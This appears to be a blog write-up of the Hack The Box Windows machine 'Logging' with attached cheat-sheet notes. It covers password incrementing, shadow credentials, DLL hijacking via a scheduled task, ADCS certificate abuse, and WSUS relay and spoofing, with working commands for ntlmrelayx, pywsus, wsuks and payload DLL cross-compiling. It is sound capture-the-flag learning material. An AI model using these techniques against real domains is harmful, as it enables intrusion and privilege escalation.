---
title: "HTB: Logging"
date: 2026-11-30
draft: false
tags: ["htb", "windows", "active-directory", "shadow-credentials", "pkinit", "protected-users", "dll-hijacking", "wsus", "adcs", "cross-compiling"]
cover:
  image: /images/htb-logging-cover.jpg
  alt: "A towering stack of server logs on a filing cabinet, a forged keycard in the open drawer and a rogue software update box leaning against it, phosphor green on black"
  relative: false
---

Logging. Windows, medium, retired. The chain in one line: credential hunting in SMB share → shadow credential → DLL hijacking → certificate abuse (ESC1-like) → WSUS spoofing.

## Initial Access

Pre-given credentials, wallace.everette: Welcome2026@. The one readable SMB share is called Logs, and contains some log files. One of the log files has a credential, svc_recovery: Em3rg3ncyPa$$2025. Testing with nxc gives the message "STATUS_ACCOUNT_RESTRICTION", no matter what password is used. Trying to get a TGT with impacket-getTGT gives an authentication error. Bloodhound shows that svc_recovery is a member of the Protected Users group. But, given that wallace.everette's password has 2026 in it, I tried getting a ticket with svc_recovery: Em3rg3ncyPa$$2026, and it appeared to give me a ticket. Testing smb kerberos auth with nxc, it throws a STATUS_USER_SESSION_DELETED error, odd. But using impacket-smbclient with kerberos works, provided you use the DC hostname not the ip. This suggests the ticket is valid. Looking at bloodhound, svc_recovery has GenericWrite over user msa_health$. Noting that ADCS is on the machine, I try a shadow credential attack, and it works! I now have a hash (NT) for msa_health$, who is a member of Remote Management Users. PtH with evil-winrm gets me a shell.

In the Documents directory of msa_health$ is a script, monitor.ps1. It states that it is using COM to monitor the state of a scheduled task called UpdateChecker. Brief enumeration with COM in powershell, using some of the commands in the script, shows there is an exe run every 3 minutes, as user jaylee.clifton. jaylee.clifton, according to bloodhound, is a member of the "IT" group. This group can enroll in a particular certificate (template UpdateSrv) and may have other privileges. The scheduled task can't be edited by msa_health$, nor can msa_health$ overwrite the exe or write in the directory or subdirectory of the exe. Analyzing the exe with dnSpy shows that it is checking for a .zip in C:\ProgramData\UpdateMonitor, unzipping and placing its (dll) contents in a subdirectory of the directory the exe is in, and loading that dll. Critically, it specifically looks for an exported function called PreUpdateCheck, and runs that function. C:\ProgramData\UpdateMonitor is writable. So, if I can create a zip with a dll with an exported function called PreUpdateCheck that runs some malicious command, that function will be run.

This was tricky. The easiest method ended up being cross-compiling it on my Kali machine. Luckily there was a log file in ProgramData that showed errors. Eventually, I got it to work. I created a dll whose exported PreUpdateCheck function gave me a reverse shell as jaylee.clifton.

## Root

Enumeration shows that WSUS is running on the machine. There is an incident report html file in a subdirectory of jaylee.clifton's home. It states that it is pointing the WSUS service at the FQDN "wsus.logging.htb", and that a scheduled task restarts the service every two minutes. I couldn't find the scheduled task via schtasks or COM enumeration. Minimal research suggests that I could spoof a WSUS server to either relay authentication or serve a malicious update. I tried adding a DNS record with bloodyAD that pointed wsus.logging.htb to my ip, and it worked. Checking periodic connections, meaning the DNS spoofing worked. The connection was coming in on the HTTPS WSUS port, 8531, meaning I would need a certificate in order to impersonate the server. Luckily, members of the IT group can enroll in the UpdateSrv template, which has ENROLLEE_SUPPLIES_SUBJECT. So, I requested a certificate using certipy*, with the subject name as the DC and most importantly with the DNS name as wsus.logging.htb. I then used a version of impacket's ntlmrelayx that supports HTTPS to start a listener that used that certificate. Unfortunately, even after finally getting everything right, the DC (target) didn't accept the relayed authentication. So, I used a different tool, wsuks, to create a malicious WSUS server that instead of an update served a malicious command of my choosing. After much tweaking, I got this to work, executing "cmd.exe /c net localgroup Administrators jaylee.clifton /add", adding jaylee.clifton to the Administrators group. I psexec'd in. Shell as root.

*Certify.exe could also be used, but the article I was reading on WSUS spoofing was using certipy, so I first requested a User certificate with Certify.exe as jaylee.clifton, then used gettgtpkinit.py and getnthash.py to get jaylee.clifton's NTLM hash, which I then passed to certipy on my Kali box.

## New Information

• Password iteration
It is worth identifying/incrementing things like years, seasons, etc in passwords.

• STATUS_ACCOUNT_RESTRICTION
If you get this response, it could mean that the user is a member of the Protected Users group.

• Protected Users group
Members of the Protected Users group have NTLM authentication disabled and credential caching disabled. If a user is a member of this group, you can't use NTLM to authenticate as them, and can't dump their credentials from memory (i.e. Mimikatz). That said, Kerberos authentication still works, so try to get a ticket!

## Certificate manipulation

pem to pfx:

```
openssl pkcs12 -export -out cert.pfx -in combined.pem -inkey combined.pem
```

or

```
openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem
```

pfx to pem:

```
openssl pkcs12 -in cert.pfx -out cert.pem -nodes
```

certificate extraction from pem:

```
openssl x509 -in combined.pem -out cert.pem
```

key extraction from pem:

```
openssl pkey -in combined.pem -out key.pem
```

pem certificate extraction from pfx:

```
openssl pkcs12 -in cert.pfx -out cert.pem -nokeys -nodes
```

pem key extraction from pfx:

```
openssl pkcs12 -in cert.pfx -out key.pem -nocerts -nodes
```

## Hash from certificate

```
python gettgtpkinit.py -dc-ip <dc_ip> -cert-pfx <cert.pfx> <domain>/<user> <outfile.ccache>
```

Copy the returned key, then:

```
KRB5CCNAME=<outfile.ccache> python getnthash.py -dc-ip <dc_ip> -key <returned_key> <domain>/<user>
```

## Creating a dll with an exported function

What is an exported function? An exported function is a function in a DLL that can be called by other code.

Skeleton exported function:

```c
__declspec(dllexport) void __stdcall SomeFunction(void) {
// <malicious_code>
}
```

## Scheduled Tasks with COM

You can enumerate scheduled tasks with COM, which can sometimes be done even by users who can't use schtasks.exe.

Basic enumeration:

```powershell
$svc = New-Object -ComObject Schedule.Service
$svc.Connect()
```

Enumerate a specific task:

```powershell
$task = $svc.GetFolder("\").GetTask("<task_name>")
$task
```

List all scheduled tasks:

```powershell
function Get-AllTasks {
  param($Folder)
  $Folder.GetTasks(1) | ForEach-Object { $_ }
  $Folder.GetFolders(0) | ForEach-Object {
    Get-AllTasks $_
  }
}
$root = $svc.GetFolder("\")
$tasks = Get-AllTasks $root
$tasks
```

## Cross compiling for Windows on Kali

```
sudo apt install -y mingw-w64 mingw-w64-tools
```

For x86 exes:

```
i686-w64-mingw32-gcc -o payload.exe payload.c -static -static-libgcc -lws2_32 -O2 -s
```

For x64 exes:

```
x86_64-w64-mingw32-gcc -o payload.exe payload.c -static -static-libgcc -lws2_32 -O2 -s
```

For x86 dlls:

```
i686-w64-mingw32-gcc -shared -o payload.dll payload.c -static-libgcc -lws2_32 -O2 -s
```

For x64 dlls:

```
x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c -static-libgcc -lws2_32 -O2 -s
```

## WSUS Relay

Over HTTP (port 8530), assuming existing redirection to your box via ARP or DNS spoof:

```
sudo iptables -t nat -A PREROUTING -p tcp --dport 8530 -j REDIRECT --to-ports 8530
ntlmrelayx.py -t ldap://<dc> -smb2support -socks --keep-relaying --http-port 8530
```

With HTTPS cert (port 8531), assuming redirection and a valid certificate. You have to use pull request #2034 of impacket, supporting HTTPS:

```
sudo iptables -t nat -A PREROUTING -p tcp --dport 8531 -j REDIRECT --to-ports 8531
ntlmrelayx.py -t ldap://<dc> -smb2support -socks --keep-relaying --http-port 8531 --https --certfile <cert.pem> --keyfile <key.pem>
```

Where cert.pem is a pem containing just the certificate, and key.pem contains only the private key.

## WSUS Spoofing

Rather than relaying, WSUS spoofing pretends to be a WSUS server and sends a malicious command instead of a valid WSUS update.

Over HTTP (8530):

Using pywsus:

```
python pywsus.py -c '/accepteula /s calc.exe' -e PsExec64.exe
```

Using wsuks:

```
sudo wsuks --serve-only -I <interface>
```

Over HTTPS (8531): make sure that when requesting a certificate, you set the dns name to the correct FQDN. With certipy it is the -dns flag.

Using wsuks:

```
sudo wsuks --serve-only --tls-cert <cert.pem> -I <interface>
```

Where cert.pem contains both the certificate and private key.
